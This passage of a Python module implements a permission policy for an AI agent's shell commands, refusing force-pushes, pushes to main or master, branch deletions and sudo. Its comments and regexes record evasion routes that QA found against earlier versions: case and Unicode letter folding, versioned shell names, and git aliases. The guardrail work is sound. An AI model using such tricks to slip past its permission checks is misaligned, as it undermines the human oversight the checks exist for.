"""Which actions a session may take on its own. Pure functions, easy to test and to audit (but
for where a `git push` naming no branch goes, its folder's branch and configuration, what an
alias of git's runs, and whether a name a checkout goes to is a branch: asked of git).

These rules are guardrails checked in Chief of Staff's permission callback, not a sandbox: a
worker with a shell can still reach anything its user account can unless OS sandboxing is on
(see SECURITY.md).
"""

import ast
import bisect
import collections
import contextlib
import contextvars
import functools
import hashlib
import itertools
import json
import os
import re
import shlex
import shutil
import stat
import subprocess
import sys
import tempfile
import threading
import time
import unicodedata
import warnings
from collections.abc import Callable, Iterable, Sequence
from dataclasses import dataclass, field
from pathlib import Path
from types import SimpleNamespace
from typing import Any

from .roles import SLACK, WORKER

GITHUB_MCP = "github-mcp-server"

# The default branch's usual names (with the branch a bare push would update, asked of the
# repository: Push.branches).
DEFAULT_BRANCHES = frozenset({"main", "master"})
# `git push` options whose value is the next word; and those that push every branch.
PUSH_VALUED = frozenset({"-o", "--push-option", "--repo", "--receive-pack", "--exec"})
PUSH_ALL = frozenset({"--all", "--mirror", "--branches"})
# A push's options that delete branches or hand the remote options of its own (Push.rewrites).
PUSH_REWRITES = frozenset({"--delete", "--prune", "--mirror", "--push-option"})
# The commands that push: an alias whose text names one may push.
PUSHING = ("push", "send-pack", "subtree")
# git's own commands (its builtins but the newest): git runs no alias of one of their names; a
# line's `git <name>` of another name may run an alias git's configuration has (Push.alias).
GIT_COMMANDS = frozenset(
    {"add", "am", "annotate", "apply", "archive", "bisect", "blame", "branch", "bugreport",
     "bundle", "cat-file", "check-attr", "check-ignore", "check-mailmap", "check-ref-format",
     "checkout", "checkout--worker", "checkout-index", "cherry", "cherry-pick", "clean", "clone",
     "column", "commit", "commit-graph", "commit-tree", "config", "count-objects", "credential",
     "credential-cache", "credential-cache--daemon", "credential-store", "describe", "diagnose",
     "diff", "diff-files", "diff-index", "diff-tree", "difftool", "fast-export", "fast-import",
     "fetch", "fetch-pack", "fmt-merge-msg", "for-each-ref", "for-each-repo", "format-patch",
     "fsck", "fsck-objects", "fsmonitor--daemon", "gc", "get-tar-commit-id", "grep",
     "hash-object", "help", "hook", "index-pack", "init", "init-db", "interpret-trailers", "log",
     "ls-files", "ls-remote", "ls-tree", "mailinfo", "mailsplit", "maintenance", "merge",
     "merge-base", "merge-file", "merge-index", "merge-ours", "merge-recursive",
     "merge-recursive-ours", "merge-recursive-theirs", "merge-subtree", "merge-tree", "mktag",
     "mktree", "multi-pack-index", "mv", "name-rev", "notes", "pack-objects", "pack-redundant",
     "pack-refs", "patch-id", "pickaxe", "prune", "prune-packed", "pull", "push", "range-diff",
     "read-tree", "rebase", "receive-pack", "reflog", "refs", "remote", "remote-ext", "remote-fd",
     "repack", "replace", "rerere", "reset", "restore", "rev-list", "rev-parse", "revert", "rm",
     "send-pack", "shortlog", "show", "show-branch", "show-index", "show-ref", "sparse-checkout",
     "stage", "stash", "status", "stripspace", "submodule--helper", "switch", "symbolic-ref",
     "tag", "unpack-file", "unpack-objects", "update-index", "update-ref", "update-server-info",
     "upload-archive", "upload-archive--writer", "upload-pack", "var", "verify-commit",
     "verify-pack", "verify-tag", "version", "whatchanged", "worktree", "write-tree"}
)  # fmt: skip
# A name an alias may have (a configuration variable's); one in an alias's text (lower case).
ALIAS_NAME = re.compile(r"[A-Za-z][A-Za-z0-9-]*")
ALIAS_WORDS = re.compile(r"[a-z][a-z0-9-]*")
# Aliases followed, one naming the next: past those, what it runs is not known.
MOST_ALIASES = 16
# git's own options before its command whose value is the next word.
GIT_VALUED = frozenset(
    {"-C", "-c", "--git-dir", "--work-tree", "--namespace", "--config-env", "--super-prefix"}
)
# Shells whose `-c` runs a command line of its own.
SHELLS = frozenset({"sh", "bash", "zsh", "dash", "ksh", "fish"})
ASSIGNMENT = re.compile(r"^[A-Za-z_][A-Za-z0-9_]*=")
# Words that open or join the shell's own constructs (`if …; then`, `while …; do`, `{ …; }`).
KEYWORDS = frozenset(
    {"if", "then", "elif", "else", "fi", "do", "done", "while", "until", "for", "!", "{", "}"}
)
# Where one simple command ends (a backquote opens or closes a command of its own).
SEPARATORS = ";&|()`\n"
# The rule v0.1.42 shipped, kept as a floor: a push it saw forcing, or naming main or master,
# is refused whatever the reading below makes of the line (it never refuses less). Each is
# tried once for each stretch of a line up to a separator (floor_force, floor_default). git's
# name in any case, as macOS's file system finds it (`GIT push -f …`, a launcher's `flock -c 'GIT
# push …'`: QA's E-5 on 0.1.81 RC3); its command and options as git reads them.
FLOOR_FORCE = re.compile(r"\b(?i:git)\s+push\b[^;&|\n]*(\s--force(-with-lease)?\b|\s-f\b|\s\+\S)")
FLOOR_DEFAULT = re.compile(r"\b(?i:git)\s+push\b[^;&|\n]*[\s:](main|master)(\s|$)")
# A push's words that delete or prune branches, mirror, or hand push options (Push.rewrites).
FLOOR_REWRITE = re.compile(
    r"\b(?i:git)\s+push\b[^;&|\n]*(\s--delete\b|\s-[a-z]*d[a-z]*\b|\s\+?:[^\s:]|\s--prune\b"
    r"|\s--mirror\b|\s-[a-z]*o|\s--push-option)"
)
GIT_PUSH_WORDS = re.compile(r"\b(?i:git)\s+push\b")
FLOOR_ENDS = re.compile(r"[;&|\n]")
# A loose `git … push`, for text the shell would not parse (an unclosed quote): its words.
GIT_WORD = re.compile(r"\bgit\b", re.IGNORECASE)
PUSH_WORD = re.compile(r"\b(?:push|send-pack)\b")
# How long a command line may be to be checked at all: a longer one is refused, saying so,
# before any rule reads it (under Ask first, where these rules apply). Every rule reads a line
# in time linear in its length (tests/test_policy.py), so this bounds the time a check takes.
MOST_LINE = 500_000
TOO_LONG = "a command line too long to check (split it into shorter commands)"
# How much of a line that may push is read, at most: past it (more words, shells and evals
# nested deeper, bare pushes in more folders than are asked of git, more of git's own
# variables) it is refused, saying why.
MOST_WORDS = 40_000
MOST_TOKENS = 2 * MOST_WORDS  # Words, separators and redirections, as first split.
MOST_NESTED = 6
MOST_FOLDERS = 8
MOST_GIT_ENV = 64
# And of all the lines read in it (`sh -c '…'`, `eval`, substitutions), at most: twice its
# own characters and so many more, so many moves to another folder (`cd`, `git -C`), each to
# a path so long.
MOST_READ = 100_000
MOST_MOVES = 256
MOST_PATH = 4096
# A line's variables put in its words: so many values a word may take, each so long (past
# them, the word is not read: not known).
MOST_VALUES = 16
MOST_VALUE = 1024
# The branches a line may have switched a folder to before a bare push, at most (past them,
# where it pushes is not known).
MOST_BRANCHES = 64
TOO_COMPLEX = "a command line too complex to check (split it into shorter commands)"
UNREADABLE_PUSH = "can't tell which branch this push updates (name the branch itself)"
SUDO_REFUSED = "sudo is not allowed"
NOT_CHECKED = "this command line could not be checked"
# Where a command substitution (`$(…)`) stood in a word: what it makes is not known here.
MADE_UP = "\x00"
# What a substitution that asks git for the checkout's branch makes, as `HEAD` names it (only
# those in current_query: `$(git branch --show-current)`…): the branch a push naming none
# updates. A variable set to one holds it with when (Line.epoch, captured): a `cd` or a switch
# after it may have made it another branch than the checkout's. (Its second character is in no
# line it is taken from: Tally.currents; else a substitution and text after it could make it.)
CURRENT = MADE_UP + "\x02"
# What asks for it: git's command, the options it must have, and whether `HEAD` follows them.
CURRENT_QUERIES = {
    "branch": (frozenset({"--show-current"}), False),
    "rev-parse": (frozenset({"--abbrev-ref"}), True),
    "symbolic-ref": (frozenset({"--short"}), True),
}
QUIET = frozenset({"-q", "--quiet"})
# A refspec whose branch its words do not say: a variable, a glob, a brace expansion.
UNREADABLE = re.compile(r"[$`*?\[{]")
# A substitution that names the default branch (`$(echo main)`).
MADE_UP_DEFAULT = re.compile(r"\$\([^()]*\b(?:main|master)\b|`[^`]*\b(?:main|master)\b")
# A value that is not plain text: a variable's, a substitution's (unless the whole of it).
UNSETTLED = re.compile(r"[$`\x00]")
# `$NAME` and `${NAME}`: a variable a line may have set (NAME=value) before its push.
VARIABLE = re.compile(r"\$(?:\{([A-Za-z_][A-Za-z0-9_]*)\}|([A-Za-z_][A-Za-z0-9_]*))")
# After a variable, in zsh: a modifier (`:t`, `:s/x/y/`, `:&`) or a subscript (`[2]`).
ZSH_AFTER = re.compile(r":[A-Za-z&]|\[")
ZSH_MODIFIED = re.compile(r"\$(?:\{[^}]*\}|[A-Za-z_][A-Za-z0-9_]*)(?::[A-Za-z&]|\[)")
# The folder a command runs in, as a word says it (`$PWD`, `${PWD}`, `$(pwd)`), and the top of
# its repository (`$(git rev-parse --show-toplevel)`, read as TOP): see Tally.moved.
HERE = re.compile(r"\$(?:PWD|\{PWD\})(?=/|$)")
# What `$(pwd)` and `$(git rev-parse --show-toplevel)` say, put in their word as these marks (a
# `$` and a character no variable's name has: never a variable's value): `pwd` says the folder
# the shell is in, whatever the line set PWD to.
PWD_MARK, TOP_MARK = "$\x01PWD", "$\x01TOP"
HERE_MADE = re.compile(re.escape(PWD_MARK) + r"(?=/|$)")
TOP = re.compile(re.escape(TOP_MARK) + r"(?=/|$)")
MADE_FOLDERS = {"pwd": PWD_MARK, "git rev-parse --show-toplevel": TOP_MARK}
# A folder not known (a `cd` that may not have run, or where a line's text cannot say).
LOST = "/" + MADE_UP
# A heredoc's start: `<<WORD`, `<<-WORD`, `<<'WORD'`, `<<"WORD"` (not `<<<`, a here-string).
HEREDOC = re.compile(r"<<(-?)[ \t]*(?:'([^'\n]*)'|\"([^\"\n]*)\"|\\?([^\s;&|()<>'\"`]+))")

# A variable's name.
NAME = re.compile(r"[A-Za-z_][A-Za-z0-9_]*")
# Commands that may set a variable of the shell they run in, or run code in it (builtins and
# reserved words): a name in their words may be set there. Of those, the ones that run text
# as code (EVALUATORS): any variable may be set, any folder gone to, by what they run.
SETTING_COMMANDS = frozenset(
    {".", "source", "eval", "exec", "command", "builtin", "time", "coproc", "alias",
     "unalias", "bind", "complete", "compgen", "compopt", "enable", "fc", "history", "trap",
     "read", "mapfile", "readarray", "printf", "getopts", "wait", "declare", "typeset",
     "local", "export", "readonly", "unset", "let", "set", "shift", "shopt", "cd", "pushd",
     "integer", "float", "vared", "zparseopts", "zstyle", "zstat", "strftime", "sysread", "print",
     "popd", "dirs", "select", "for", "case", "function", "in", "do", "done", "then", "else",
     "elif", "fi", "if", "while", "until", "esac", "{", "}", "!", "[[", "]]", "caller", "hash",
     "emulate"}
)  # fmt: skip
EVALUATORS = frozenset({".", "source", "eval", "trap", "alias", "fc", "bind", "complete",
                        "compgen", "enable", "emulate"})  # fmt: skip
WRAPPERS = frozenset({"command", "builtin", "time", "exec"})
# A command's name that is plain text (no variable, substitution, glob or quote in it).
PLAIN_NAME = re.compile(r"[A-Za-z0-9_./+:@%,~-]+|\[\[?")


# Windows' endings of a program's name (`gh.exe`): program_of.
PROGRAM_ENDINGS = (".exe", ".cmd", ".bat", ".com")
# The letters macOS's file system finds as plain ones, past lower case (APFS folds a name's case
# as Unicode does: sudo spelled with the long s, U+017F, is sudo, `ﬁnd` find, `ßh` ssh; QA's E-5r
# on 0.1.81 RC4; lower case makes the Kelvin sign's K a k, and ẞ ß). Each other letter it folds
# folds to one no name a check reads is spelled with (a letter with a mark); the Greek question
# mark (U+037E) it finds as `;`, which no such name holds, kept as it is: never a separator the
# shell doesn't see.
APFS_LETTERS = {"\u00df": "ss", "\u017f": "s", "\ufb00": "ff", "\ufb01": "fi", "\ufb02": "fl",
                "\ufb03": "ffi", "\ufb04": "ffl", "\ufb05": "st", "\ufb06": "st"}  # fmt: skip


def folded(text: str) -> str:
    """A name, or a line's text, in lower case as macOS's file system finds a name: `SUDO`,
    sudo with the long s (U+017F) and `ﬁnd` are sudo and find (APFS_LETTERS). Each letter's own
    replace, in time linear in the text (an ASCII one's: lower case alone)."""
    text = text.lower()
    if text.isascii():
        return text
    for letter, plain in APFS_LETTERS.items():
        if letter in text:
            text = text.replace(letter, plain)
    return text


# A shell by a name with its version, as a system may install one (`bash5`, `ksh93`, `zsh-5.9`):
# read as that shell (0.1.82; QA's on 0.1.81 RC3: `cat s.sh | ksh93` fed a shell unread).
VERSIONED_SHELL = re.compile(
    r"(sh|bash|zsh|dash|ksh|fish|ash|csh|tcsh|mksh|yash|posh|rbash|oksh|pdksh|loksh)"
    r"[-_.]?\d[\w.+-]*"
)


@functools.lru_cache(maxsize=1024)
def program_of(word: str) -> str:
    """The program a command's name runs, as the system finds it: past its folder, in lower
    case (macOS's file system ignores case: `GIT` runs git; and folds it as Unicode does, `ﬁnd`
    runs find: folded), without a Windows ending; a shell by its versioned name as that shell
    (VERSIONED_SHELL). Kept: the floor's readers each ask it of each command (0.1.75: a run of
    functions, of thousands)."""
    name = word.rsplit("/", 1)[-1]
    if "\\" in name:
        name = name.rsplit("\\", 1)[-1]
    name = folded(name)
    name = name.rsplit(".", 1)[0] if name.endswith(PROGRAM_ENDINGS) else name
    versioned = VERSIONED_SHELL.fullmatch(name) if "sh" in name else None
    return versioned.group(1) if versioned else name


def git_named(word: str) -> str:
    """The command git runs for the word that names it: one of its own (GIT_COMMANDS) only as
    written (`git PUSH` it refuses, an alias so named aside); another, a program `git-<word>`
    of git's own folder or the PATH, as macOS's file system finds it: folded (`git SUBTREE push`
    runs git-subtree, `git CREDENTIAL-OSXKEYCHAIN get` the keychain's helper; QA's E-5r on
    0.1.81 RC4, its class)."""
    name = folded(word)
    return word if name == word or name in GIT_COMMANDS else name


def command_name(words: list[str]) -> tuple[str, int]:
    """The name a simple command runs (past reserved words and assignments before it; past
    `command`, `builtin`, `exec`, and `time` first, and their options), and where its
    arguments start."""
    index = 0
    while index < len(words) and words[index] in KEYWORDS:
        index += 1
    first = index
    while index < len(words) and isinstance(words[index], Assignment):
        index += 1
    while index < len(words) and words[index] in WRAPPERS:
        if words[index] == "time" and index != first:
            break  # After an assignment, `time` is no reserved word: the program.
        index += 1
        while index < len(words) and words[index].startswith("-"):
            index += 1
    return (words[index], index + 1) if index < len(words) else ("", len(words))


def same_words(words: Sequence[str], before: Sequence[str] | None) -> bool:
    """Whether a command's words are the very words of the command before it, one by one: a
    stretch a line repeats is read once (words_of), so a reader that read the one before passes
    it at once where reading it again adds nothing (0.1.76: a PATH set again and again, 30,000
    times, each command read anew by each reader)."""
    if words is before:
        return True
    if not words or before is None or len(words) != len(before) or words[0] is not before[0]:
        return False
    return len(words) == 1 or all(word is was for word, was in zip(words, before, strict=True))


def named(text: str) -> tuple[dict[str, int], dict[str, int]]:
    """How often each name stands in a text as a whole word, anywhere (in quotes, comments,
    heredocs too); and how often of those as a variable read (`$NAME`, `${NAME}`)."""
    every: dict[str, int] = {}
    read: dict[str, int] = {}
    for found in NAME.finditer(text):
        at, end = found.span()
        before = text[at - 1] if at else ""
        if before.isalnum() or before == "_":
            continue  # Within a word (`9B`).
        name = found.group()
        every[name] = every.get(name, 0) + 1
        if before == "$" or (
            before == "{" and text[at - 2 : at - 1] == "$" and text[end : end + 1] == "}"
        ):
            read[name] = read.get(name, 0) + 1
    return every, read


def names_made_up(name: str, words: list[str]) -> bool:
    """Whether a command may set a variable whose name the line makes up as it runs (`read
    "$N"`, `export "$N=x"`, `printf -v "$N"`), or one that stands for another (`declare -n`)."""
    if name == "printf":
        targets = [after for before, after in itertools.pairwise(words) if before == "-v"]
        words = targets + [word[2:] for word in words if word.startswith("-v") and word[2:]]
    elif name in {"export", "declare", "typeset", "local", "readonly"}:
        if any(word.startswith("-") and "n" in word for word in words):
            return True
        words = [word.partition("=")[0] for word in words]
    elif name not in {"read", "mapfile", "readarray", "getopts", "unset", "wait", "select"}:
        return False
    return any(UNSETTLED.search(word) for word in words)


def placed(
    text: str, parse: Callable[[str], Any] = lambda text: shell_commands(text)
) -> dict[str, int] | None:
    """How often each name stands, in a line, where it cannot be set: in the words given to a
    command that cannot set a variable of the shell running it (any command but
    SETTING_COMMANDS, by a plain name; `git branch`, `-m "Fix branch handling"`), in what its
    command substitutions run, and in heredocs that expand nothing. None when the line may
    set any variable without naming it (it runs EVALUATORS, or a command whose name it makes
    up), or is past what is read here."""
    counted: dict[str, int] = {}
    budget, pending = 2 * len(text) + MOST_READ, [text]
    while pending:
        text = pending.pop()
        budget -= len(text)
        parsed = parse(text) if budget >= 0 else None
        if parsed is None:
            return None
        commands, inside = parsed
        pending += inside
        for body, quoted in heredocs(text)[1]:
            every, read = named(body) if quoted else ({}, {})
            for name, times in every.items():  # (Not its `$NAME`s: counted as read, as text.)
                counted[name] = counted.get(name, 0) + times - read.get(name, 0)
        for _, words in commands:
            name, start = command_name(words)
            if not name:
                continue
            if (
                name in EVALUATORS
                or not PLAIN_NAME.fullmatch(name)
                or names_made_up(name, words[start:])
            ):
                return None
            if name in SETTING_COMMANDS and "/" not in name:
                continue
            for word in words[start:]:
                for found in NAME.finditer(word):
                    at = found.start()
                    before = word[at - 1] if at else ""
                    if (
                        before.isalnum()
                        or before in {"_", "$"}
                        or word[max(at - 2, 0) : at] == "${"
                    ):
                        continue
                    counted[found.group()] = counted.get(found.group(), 0) + 1
    return counted


class TooComplexError(Exception):
    """A line that takes more to read than is read here (MOST_TOKENS, MOST_READ, MOST_MOVES,
    MOST_PATH, Tally.expands)."""


@dataclass
class Push:
    """One `git push`: whether it forces, the branches it updates for sure, and whether which
    it updates cannot be read from its words (a refspec in a variable it did not set, a glob,
    a substitution's destination, configuration that cannot be read here, an alias, another
    repository's bare push). A bare push (no refspec, `HEAD`, or the checkout's branch as a
    substitution asks git for it) updates where its folder's branch goes: asked of git (with
    git's configuration, for one naming no refspec: `configured`), unless the line made a
    branch or switched to one first (`bare_new`, joined by `&&`; when a checkout's, only if git
    has that branch: `bare_check`, else as if it had not switched: `alt_*`); a checkout or
    switch before it may have gone elsewhere too (`bare_also`)."""

    forced: bool = False
    # It deletes a branch (`--delete`, `-d`, `:branch`), may delete others (`--prune`, `--mirror`)
    # or carries push options (`-o`): as a forced one, only a worker's own branches may be so; and
    # whether it does more than delete those it names (`prunes`: those but the first).
    rewrites: bool = False
    prunes: bool = False
    branches: set[str] | None = field(default_factory=set)  # None: every branch.
    # (At most MOST_BRANCHES of them; past those, only main and master: what is judged.)
    bare_in: str | None = None  # The folder a bare push runs in.
    bare_new: str = ""
    bare_also: frozenset[str] = frozenset()
    unknown: bool = False
    made_up: bool = False  # A refspec a substitution makes as a whole.
    nested: bool = False  # In a line a command runs (`eval`, `sh -c`, a substitution).
    current: bool = False  # The checkout's branch, as git said it (CURRENT): as `HEAD`.
    configured: bool = False  # It names no refspec: where git's configuration says (Pushing).
    mapped: bool = False  # It names the checkout's branch (current), no `:`: as configured.
    mode: str | None = None  # push.default on its command line (`-c`), over the folder's.
    bare_check: bool = False
    alt_new: str = ""
    alt_also: frozenset[str] = frozenset()
    alt_unknown: bool = False
    upstreams_set: bool = False  # The line may set a branch's upstream (`branch -u`, `-t`…).
    # A command whose name a variable or a substitution holds, on a line that says push: maybe
    # a push (or a shell fed a script: refused for that, fed_script, when it is one).
    anonymous: bool = False
    # A git command of no name of git's (`git p origin main`, the alias's name in lower case),
    # with the git that ran it (`via`): the push its folder's configuration makes of it, as an
    # alias, if any (through_alias), placed as this one is when bare; or not known, whatever
    # the configuration says (`alias_unknown`: a line that may set it, another repository's).
    # "?": git's command not known (`git $C`); "$": a command not known, with these words.
    alias: str = ""
    via: "Git | None" = None
    alias_unknown: bool = False
    # Where it goes (0.1.73, push_repo): the remote or URL its words name ("" for none: its
    # branch's), from the folder it runs in; None when not read (another command than push's).
    remote: str | None = None
    folder: str = ""
    redirected: bool = False  # Its command line sets where remotes go (`-c url.…`, `-c remote.…`).

    def key(self) -> tuple:
        branches = None if self.branches is None else frozenset(self.branches)
        return (self.forced, self.rewrites, self.prunes, branches, self.bare_in, self.bare_new,
                self.bare_also,
                self.unknown, self.made_up, self.nested, self.current, self.configured,
                self.mapped, self.mode, self.bare_check, self.alt_new, self.alt_also,
                self.alt_unknown, self.upstreams_set, self.anonymous, self.alias,
                self.via.key() if self.via else None, self.alias_unknown, self.remote,
                self.folder, self.redirected)  # fmt: skip


@dataclass
class Switched:
    """What a line did to a folder's branch before a push. A branch it made or switched to
    (`new`, where in the line; `checkout`: a `git checkout` of a name, a switch only if it is a
    branch), with what came before it (`prior_also`, `prior_unknown`: what counts when that
    switch may have failed); branches it made without switching (`made`); where checkouts after
    it may have gone (`also`), or somewhere not named (`unknown`)."""

    new: str = ""
    new_at: int = 0
    made: dict[str, int] = field(default_factory=dict)
    also: set[str] = field(default_factory=set)
    unknown: bool = False
    prior_also: set[str] = field(default_factory=set)
    prior_unknown: bool = False
    checkout: bool = False

    def switched_to(self, name: str, at: int, checkout: bool = False) -> "Switched":
        """It switched to `name` (made it, or a branch there is), at `at`: what came before is
        kept, for when that may have failed."""
        self.prior_also |= self.also | ({self.new} if self.new else set())
        self.prior_unknown = self.prior_unknown or self.unknown
        self.new, self.new_at, self.also, self.unknown = name, at, set(), False
        self.checkout = checkout
        return self.capped()

    def capped(self) -> "Switched":
        """Past MOST_BRANCHES names where it may be, where is not known."""
        if len(self.prior_also) > MOST_BRANCHES:
            self.prior_also, self.prior_unknown = set(), True
        if len(self.also) > MOST_BRANCHES:
            self.also, self.unknown = set(), True
        return self


def pushed_branch(refspec: str) -> str:
    """The branch a refspec updates on the remote: `main`, `HEAD:main`, `+refs/heads/main`,
    `:main` (deleting it) and `src:refs/heads/main` all update `main`."""
    destination = refspec.lstrip("+").rsplit(":", 1)[-1]
    for prefix in ("refs/heads/", "heads/"):
        destination = destination.removeprefix(prefix)
    return destination


def expanded(folder: str, path: str, physical: bool = False) -> str:
    """`path` from `folder`, `~` expanded; `folder` itself when it cannot be (an unknown user's
    home: the shell's `cd` fails there, and the command goes on where it was). Read as the
    shell's `cd` reads it (`..` takes off the name before it, a link's too); `physical`, as
    `cd -P` and `git -C` do (`..` of a link is its target's parent). One not known (a variable
    the line did not set, a substitution's, LOST) stays not known."""
    try:
        joined = str(Path(folder) / Path(path).expanduser())
    except (RuntimeError, ValueError):
        return folder
    if UNSETTLED.search(joined):
        return joined
    try:  # (Each link resolved as it comes, its `..` then of its target: as the system goes.)
        return os.path.realpath(joined) if physical else os.path.normpath(joined)
    except (OSError, ValueError):  # A name the system cannot take (`\ud800`): not known.
        return LOST


# The characters each scanner below stops at; what lies between is copied whole.
COMMENT_STOPS = re.compile(r"[\\'\"#]")
HEREDOC_STOPS = re.compile(r"[\\'\"#]|\(\(|\)\)|(?<!<)<<(?!<)")
BODY_STOPS = re.compile(r"[\\'\"#\n]|\(\(|\)\)|(?<!<)<<(?!<)")  # A heredoc's body to come.
SUBSTITUTION_STOPS = re.compile(r"[\\'\"$`]")
QUOTED_STOPS = re.compile(r'["\\]')
PARENTHESES = re.compile(r"[()]")


def quoted_end(text: str, index: int) -> int:
    """Where the quote opened at `index` ends, past its closing quote (the end of the text when
    it never closes); in double quotes a backslash escapes the character after it, and a
    command substitution is read whole (construct_end)."""
    if text[index] == "'":
        end = text.find("'", index + 1)
        return len(text) if end < 0 else end + 1
    return construct_end(text, index + 1, '"')[1]


def plain_run(text: str, index: int, stops: re.Pattern) -> tuple[int, bool | None]:
    """Where the run of characters from `index` that are none of `stops` ends, and whether its
    last character starts a word after it (None for an empty run)."""
    stop = stops.search(text, index)
    at = stop.start() if stop else len(text)
    if at == index:
        return at, None
    last = text[at - 1]
    return at, last in " \t\r" or last in SEPARATORS


def without_comments(text: str) -> str:
    """A command line without its comments, as bash reads them: a word that starts with `#`,
    unquoted, to the end of its line (`fix#12` is a word, `'#'` a quoted one)."""
    if "#" not in text:
        return text
    kept, start, index = [], True, 0
    while index < len(text):
        at, starts = plain_run(text, index, COMMENT_STOPS)
        if starts is not None:
            kept.append(text[index:at])
            start, index = starts, at
            continue
        char = text[index]
        if char == "\\":
            kept.append(text[index : index + 2])
            index += 2
            start = False
        elif char in "'\"":
            end = quoted_end(text, index)
            kept.append(text[index:end])
            index, start = end, False
        elif start:  # A comment: to its line's end.
            end = text.find("\n", index)
            index = len(text) if end < 0 else end
        else:
            kept.append(char)
            index += 1
            start = False
    return "".join(kept)


# line_starts of the texts read last, by the text itself (not by its value: comparing two
# long texts equal in value, at each heredoc, would take time growing with the line).
LINES: dict[int, tuple[str, tuple[dict[str, list[int]], dict[str, list[int]]]]] = {}


def line_starts(text: str) -> tuple[dict[str, list[int]], dict[str, list[int]]]:
    """Where each line of a text starts, by what it says, and by what it says once its leading
    tabs are dropped (found once a text)."""
    known = LINES.get(id(text))
    if known is not None and known[0] is text:
        return known[1]
    if len(LINES) >= 8:
        LINES.clear()
    found = lines_of(text)
    LINES[id(text)] = (text, found)
    return found


def lines_of(text: str) -> tuple[dict[str, list[int]], dict[str, list[int]]]:
    said: dict[str, list[int]] = {}
    untabbed: dict[str, list[int]] = {}
    at = 0
    for line in text.split("\n"):
        if at >= len(text):
            break
        said.setdefault(line, []).append(at)
        untabbed.setdefault(line.lstrip("\t"), []).append(at)
        at += len(line) + 1
    return said, untabbed


def heredoc_at(text: str, index: int) -> tuple[str, bool, bool, int] | None:
    """The heredoc a `<<WORD` at `index` opens (not `<<<`, a here-string): its word, whether
    tabs are dropped from its lines (`<<-WORD`), whether the word is quoted (its body then
    expands nothing), and where `<<WORD` ends; None when there is none."""
    if not text.startswith("<<", index) or text.startswith("<<<", index):
        return None
    if (index and text[index - 1] == "<") or not (found := HEREDOC.match(text, index)):
        return None
    quoted = found.group(4) is None or found.group(0).find("\\") >= 0
    word = next(group for group in found.groups()[1:] if group is not None)
    return word, bool(found.group(1)), quoted, found.end()


def bodies_end(
    text: str, index: int, pending: list[tuple[str, bool, bool]]
) -> tuple[int, list[tuple[str, bool]]]:
    """Past the bodies of the heredocs `pending`, read from `index` (the line after the one
    they were opened on): each up to the first line after it that is its word; and the
    bodies, each with whether its word is quoted (if not, the shell runs its substitutions). A
    body with no line to end it is no heredoc: what is left is read from there as it is."""
    said, untabbed = line_starts(text)
    bodies = []
    for word, tabs, quoted in pending:
        starting = (untabbed if tabs else said).get(word, [])
        ending = bisect.bisect_left(starting, index)
        if ending == len(starting):  # Never ended: not taken for a heredoc.
            break
        end = starting[ending]
        stop = text.find("\n", end)
        bodies.append((text[index:end], quoted))
        index = len(text) if stop < 0 else stop + 1
    return index, bodies


def without_heredocs(text: str) -> tuple[str, list[str]]:
    """A command line without its heredocs' bodies (heredocs), and those whose word is not
    quoted, given apart: the shell runs their substitutions."""
    kept, bodies = heredocs(text)
    return kept, [body for body, quoted in bodies if not quoted]


def heredocs(text: str) -> tuple[str, list[tuple[str, bool]]]:
    """A command line without its heredocs' bodies, as bash reads them: after the line a
    `<<WORD` (unquoted, outside a comment, not in `((…))`) stands on, each line up to one that
    is WORD (its tabs first dropped for `<<-WORD`). What a body says is text, not commands (an
    apostrophe in it is no quote). The bodies, each with whether its word was quoted. A body
    with no line to end it is kept."""
    if "<<" not in text:
        return text, []
    kept, start, index, pending, bodies, arithmetic = [], True, 0, [], [], 0
    while index < len(text):
        at, starts = plain_run(text, index, BODY_STOPS if pending else HEREDOC_STOPS)
        if starts is not None:
            kept.append(text[index:at])
            start, index = starts, at
            continue
        char = text[index]
        if char == "\\":
            kept.append(text[index : index + 2])
            index += 2
            start = False
            continue
        if char in "'\"":
            end = quoted_end(text, index)
            kept.append(text[index:end])
            index, start = end, False
            continue
        if char == "#" and start:
            end = text.find("\n", index)
            end = len(text) if end < 0 else end
            kept.append(text[index:end])
            index = end
            continue
        if text.startswith("((", index):
            arithmetic += 1  # `$((1<<2))`, `((x<<=1))`: no heredoc in arithmetic.
        elif text.startswith("))", index) and arithmetic:
            arithmetic -= 1
        elif char == "<" and not arithmetic and (heredoc := heredoc_at(text, index)):
            pending.append(heredoc[:3])
            kept.append(text[index : heredoc[3]])
            index = heredoc[3]
            start = False
            continue
        elif char == "\n" and pending:
            kept.append(char)
            index, found = bodies_end(text, index + 1, pending)
            bodies += found
            pending = []
            start = True
            continue
        kept.append(char)
        start = char in " \t\r" or char in SEPARATORS
        index += 1
    return "".join(kept), bodies


INNER_STOPS = re.compile(r"[\\'\"()<\n]|(?<![\w$-])(?:case|esac)(?![\w-])")
DOUBLE_QUOTED_STOPS = re.compile(r'["\\$]')
BACKQUOTE_STOPS = re.compile(r"[\\`]")


# The reserved words a command may follow (`then case …`): a command starts after them.
LEADING = frozenset({"then", "do", "else", "elif", "if", "while", "until", "!", "time", "-p", "in"})
ENDING = frozenset(" \t\n;&|(){}")


def starts_command(text: str, at: int) -> bool:
    """Whether the word at `at` stands where a command starts: after a separator, or a
    reserved word a command follows (looked back over a few characters only)."""
    index = at
    while index and text[index - 1] in " \t":
        index -= 1
    if not index or text[index - 1] in ";\n&|(){":
        return True
    start = index
    while start and index - start < 6 and text[start - 1] not in ENDING:
        start -= 1
    return (not start or text[start - 1] in ENDING) and text[start:index] in LEADING


def construct_end(text: str, index: int, opened: str) -> tuple[int, int]:
    """Where a double-quoted string (`opened` '"') or a command substitution (`opened` "$(")
    whose text starts at `index` ends: the end of its text, and past what closes it (the
    text's end for both when nothing does). What is nested in it is read whole, as bash reads
    it, in one pass: in double quotes, a backslash's character and a substitution; in a
    substitution, quotes, parentheses (other substitutions), heredocs' bodies (text: an
    apostrophe in one is no quote; not in arithmetic, `$((…))`), and a `case` up to its
    `esac` (a pattern's `)` in it is no end, as bash 4 and later read it)."""
    stack, pending = [opened], []
    arithmetic = int(opened == "$(" and text.startswith("(", index))
    while stop := (DOUBLE_QUOTED_STOPS if stack[-1] == '"' else INNER_STOPS).search(text, index):
        at = stop.start()
        char, index = text[at], at + 1
        if char == "\\":
            index = at + 2
        elif stack[-1] == '"':
            if char == '"':
                stack.pop()
            elif text.startswith("$(", at):
                stack.append("$(")
                arithmetic += text.startswith("((", at + 1)
                index = at + 2
        elif char == "'":
            index = quoted_end(text, at)
        elif char == '"':
            stack.append('"')
        elif char in "ce":  # `case`, `esac`: in a case, a `)` may end a pattern.
